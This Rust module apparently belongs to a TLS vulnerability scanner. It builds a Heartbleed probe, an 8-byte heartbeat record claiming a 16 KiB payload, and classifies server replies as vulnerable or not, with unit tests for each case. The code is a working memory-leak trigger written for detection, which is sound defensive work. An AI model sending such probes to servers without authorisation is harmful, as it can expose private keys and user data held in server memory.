use super::HeartbleedResult;
use crate::Result;
use crate::constants::{CONTENT_TYPE_HEARTBEAT, HEARTBEAT_REQUEST};

const CLAIMED_PAYLOAD_LEN: u16 = 0x4000;
/// The record holds only the type byte and the payload-length claim: the lie
/// is in the heartbeat's payload_length, never in the record length. A record
/// length covering the claimed payload makes the server wait for 16 KiB that
/// never arrive, so even a vulnerable server would never answer.
const REQUEST_RECORD_BODY_LEN: u16 = 3;
const MIN_SUSPICIOUS_RESPONSE: usize = 16;
const WARNING_THRESHOLD: usize = 32;

pub(super) const BYTES_SENT: usize = 8;

/// Oversized heartbeat request in a record of the negotiated `record_version`.
/// OpenSSL answers a record whose version differs from the negotiated one with
/// a protocol_version alert, so a fixed TLS 1.2 record left TLS 1.0/1.1-only
/// servers untested.
pub(super) fn malicious_request(record_version: u16) -> Result<Vec<u8>> {
    let version = record_version.to_be_bytes();
    let heartbeat_msg_len = REQUEST_RECORD_BODY_LEN.to_be_bytes();

    Ok(vec![
        CONTENT_TYPE_HEARTBEAT,
        version[0],
        version[1],
        heartbeat_msg_len[0],
        heartbeat_msg_len[1],
        HEARTBEAT_REQUEST,
        (CLAIMED_PAYLOAD_LEN >> 8) as u8,
        (CLAIMED_PAYLOAD_LEN & 0xff) as u8,
    ])
}

pub(super) fn classify_response(response: &[u8]) -> HeartbleedResult {
    let bytes_received = response.len();
    let valid_heartbeat_response = super::heartbeat_response::is_valid(response);
    let vulnerable = bytes_received >= MIN_SUSPICIOUS_RESPONSE && valid_heartbeat_response;

    HeartbleedResult {
        vulnerable,
        bytes_received,
        bytes_sent: BYTES_SENT,
        details: details(bytes_received, valid_heartbeat_response, vulnerable),
        tested: bytes_received >= MIN_SUSPICIOUS_RESPONSE,
        protocol_refused: false,
        declined: false,
        negotiated: None,
    }
}

fn details(bytes_received: usize, valid_heartbeat_response: bool, vulnerable: bool) -> String {
    if vulnerable {
        if bytes_received < WARNING_THRESHOLD {
            return format!(
                "VULNERABLE: Heartbleed detected. Received {} bytes (sent {} bytes, claimed {} bytes in heartbeat). \
                 NOTE: Response size is small, manual verification recommended.",
                bytes_received, BYTES_SENT, CLAIMED_PAYLOAD_LEN
            );
        }

        return format!(
            "VULNERABLE: Heartbleed detected. Received {} bytes (sent {} bytes, claimed {} bytes). Memory leak confirmed.",
            bytes_received, BYTES_SENT, CLAIMED_PAYLOAD_LEN
        );
    }

    if bytes_received == 0 {
        return "Connection closed by server during heartbeat test - inconclusive. \
             Server may have rejected malformed heartbeat (not vulnerable) or \
             may have crashed (potentially vulnerable). Manual verification recommended."
            .to_string();
    }

    if !valid_heartbeat_response {
        return format!(
            "Not vulnerable - Response does not appear to be a valid heartbeat response. \
             Received {} bytes. Manual verification recommended if server returned unexpected data.",
            bytes_received
        );
    }

    format!(
        "Not vulnerable - Received {} bytes (sent {} bytes, claimed {} bytes, threshold: {})",
        bytes_received, BYTES_SENT, CLAIMED_PAYLOAD_LEN, MIN_SUSPICIOUS_RESPONSE
    )
}

#[cfg_attr(coverage_nightly, coverage(off))]
#[cfg(test)]
mod tests {
    use super::*;
    use crate::constants::TLS_RECORD_HEADER_SIZE;

    #[test]
    fn malicious_request_uses_oversized_payload_claim() {
        let request = malicious_request(0x0301).expect("request should build");

        assert_eq!(request.len(), BYTES_SENT);
        assert_eq!(&request[1..3], &[0x03, 0x01]);
        assert_eq!(request[0], CONTENT_TYPE_HEARTBEAT);
        // The record length is honest (type + payload_length only); the
        // oversized claim lives in the heartbeat payload_length.
        assert_eq!(u16::from_be_bytes([request[3], request[4]]), 3);
        assert_eq!(request.len(), TLS_RECORD_HEADER_SIZE + 3);
        assert_eq!(
            u16::from_be_bytes([request[6], request[7]]),
            CLAIMED_PAYLOAD_LEN
        );
    }

    #[test]
    fn valid_large_heartbeat_response_is_vulnerable() {
        let mut response = vec![0x18, 0x03, 0x03, 0x00, 0x20, 0x02, 0x00, 0x1d];
        response.extend(vec![0u8; 29]);

        let result = classify_response(&response);

        assert!(result.vulnerable);
        assert!(result.tested);
    }

    #[test]
    fn small_valid_heartbeat_leak_requests_manual_verification() {
        let response = [
            0x18, 0x03, 0x03, 0x00, 0x0b, 0x02, 0x00, 0x08, 1, 2, 3, 4, 5, 6, 7, 8,
        ];

        let result = classify_response(&response);

        assert!(result.vulnerable);
        assert!(result.tested);
        assert!(result.details.contains("manual verification recommended"));
    }

    #[test]
    fn valid_short_heartbeat_response_does_not_meet_suspicious_threshold() {
        let response = [0x18, 0x03, 0x03, 0x00, 0x04, 0x02, 0x00, 0x01, 0xaa];

        let result = classify_response(&response);

        assert!(!result.vulnerable);
        assert!(!result.tested);
        assert!(result.details.contains("threshold: 16"));
    }

    #[test]
    fn invalid_heartbeat_response_is_reported_as_not_vulnerable() {
        let result = classify_response(&[0x15, 0x03, 0x03, 0x00, 0x02, 0x02, 0x40, 0x00]);

        assert!(!result.vulnerable);
        assert!(!result.tested);
        assert!(
            result
                .details
                .contains("not appear to be a valid heartbeat response")
        );
    }

    #[test]
    fn empty_response_is_inconclusive() {
        let result = classify_response(&[]);

        assert!(!result.vulnerable);
        assert!(!result.tested);
        assert!(result.details.contains("inconclusive"));
    }
}
